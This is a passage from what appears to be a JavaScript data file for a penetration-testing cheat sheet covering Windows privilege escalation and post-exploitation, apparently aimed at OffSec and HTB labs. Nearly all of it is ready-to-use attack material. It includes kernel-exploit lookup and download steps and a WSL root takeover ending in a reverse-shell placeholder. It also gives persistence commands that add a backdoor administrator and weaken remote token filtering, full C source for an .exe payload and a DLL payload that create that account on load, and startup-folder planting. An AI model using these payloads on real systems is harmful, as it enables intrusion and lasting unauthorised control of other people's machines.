set session X

# 6. Run the exploit - on success you get a new SYSTEM session
run`,
                code_language: synt_bash,
            },
            {
                title: "Kernel exploits (manual)",
                description: "Pre-compiled kernel exploits - last resort, may crash the target.",
                code: `# 1. List candidate exploits from the systeminfo output (attacker machine)
./windows-exploit-suggester.py --update
./windows-exploit-suggester.py --database GENERATED_FILE.xlsx --systeminfo OUTPUT_WINDOWS_SYSTEMINFO.txt

# 2. Get pre-compiled kernel exploits, sorted by MS number (attacker machine)
git clone https://github.com/SecWiki/windows-kernel-exploits

# 3. Upload the matching exploit (right arch) and run it per its README, e.g.:
# https://github.com/SecWiki/windows-kernel-exploits/tree/master/MS10-059`,
                code_language: synt_bash,
            },
            {
                title: "Windows Subsystem for Linux (WSL)",
                description: "WSL installed? Its filesystem may hold credentials; root inside WSL is easy.",
                code: `# 1. Browse the WSL root filesystem from Windows (path differs per distro package)
cd C:\\Users\\$($env:USERNAME)\\AppData\\Local\\Packages\\CanonicalGroupLimited.UbuntuonWindows_79rhkp1fndgsc\\LocalState\\rootfs\\

# 2a. Search for bash.exe (run from C:\\ in cmd)
dir /s bash.exe

# 2b. Search for wsl.exe (run from C:\\ in cmd)
dir /s wsl.exe

# 3. Check the user, set root as default (distro exe), re-check, spawn a shell
wsl whoami
./ubuntun1604.exe config --default-user root
wsl whoami
wsl python -c 'BIND_OR_REVERSE_SHELL_PYTHON_CODE'
`,
                code_language: synt_bash,
            },
        ]
    },
    {
        chapter: "11. Post-exploitation",
        checks: [
            {
                title: "Flag files on C:\\",
                description: "Find and print local.txt/proof.txt (OffSec) and user.txt/root.txt (HTB).",
                code: `# 1. Find and print 'local.txt' and 'proof.txt' (OffSec)
Get-ChildItem -Path C:\\ -Include "local.txt", "proof.txt" -Recurse -ErrorAction SilentlyContinue | ForEach-Object { "\`n[+] $($_.FullName)"; type $_.FullName }

# 2. Find and print 'user.txt' and 'root.txt' (HTB)
Get-ChildItem -Path C:\\ -Include "user.txt", "root.txt" -Recurse -ErrorAction SilentlyContinue | ForEach-Object { "\`n[+] $($_.FullName)"; type $_.FullName }
`,
                code_language: synt_powershell,
            },
            {
                title: "Persistence: admin user, payloads, startup",
                description: "Keep SYSTEM access: admin user, .exe/.dll payload or startup app - remove afterwards.",
                code: ``,
                code_language: synt_powershell,
                command_list: [
                    {
                        "description": "Add a new admin user",
                        "command": `# 1. Create user, add it to Administrators, set LocalAccountTokenFilterPolicy = 1
net user "tempUserG" "DiffPword951" /add
net localgroup Administrators "tempUserG" /add
reg add "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System" /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f`
                    },
                    {
                        "description": "Add a new admin user (.exe)",
                        "command": `# 1. Save the payload below as payload.c and compile it (attacker machine)
x86_64-w64-mingw32-gcc payload.c -o payload.exe

### --- START PAYLOAD --- ###
#include <stdlib.h>

int main ()
{
  int i;
  
  i = system ("net user tempUserG DiffPword951 /add");
  i = system ("net localgroup Administrators tempUserG /add");
  i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
  
  return 0;
}
### --- END PAYLOAD --- ###`
                    },
                    {
                        "description": "Add a new admin user (.dll)",
                        "command": `# 1. Save the payload below as dll.cpp and compile it (attacker machine)
x86_64-w64-mingw32-gcc dll.cpp --shared -o output.dll

### - start DLL payload - ###

#include <windows.h>
 
BOOL APIENTRY DllMain(
HANDLE hModule,// Handle to DLL module
DWORD ul_reason_for_call,// Reason for calling function
LPVOID lpReserved ) // Reserved
{
    switch ( ul_reason_for_call )
    {
        case DLL_PROCESS_ATTACH: // A process is loading the DLL.
        
        int i;
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
        
        case DLL_THREAD_ATTACH: // A process is creating a new thread.
        
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
        
        case DLL_THREAD_DETACH: // A thread exits normally.
        
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
        
        case DLL_PROCESS_DETACH: // A process unloads the DLL.
        
        i = system ("net user tempUserG DiffPword951 /add");
        i = system ("net localgroup Administrators tempUserG /add");
        i = system ("reg add HKLM\\\\SOFTWARE\\\\Microsoft\\\\Windows\\\\CurrentVersion\\\\Policies\\\\System /v LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f");
        break;
    }
    return TRUE;
}

### - end DLL payload - ###`
                    },
                    {
                        "description": "Add a startup application",
                        "command": `# 1. Add a startup application (requires admin)
copy "C:\\Path\\To\\YourFile.exe" "C:\\ProgramData\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"

# 2. For a specific user
copy "C:\\Path\\To\\YourFile.exe" "C:\\Users\\<USERNAME>\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\"
`
                    }
                ]
            },
        ]
    },
]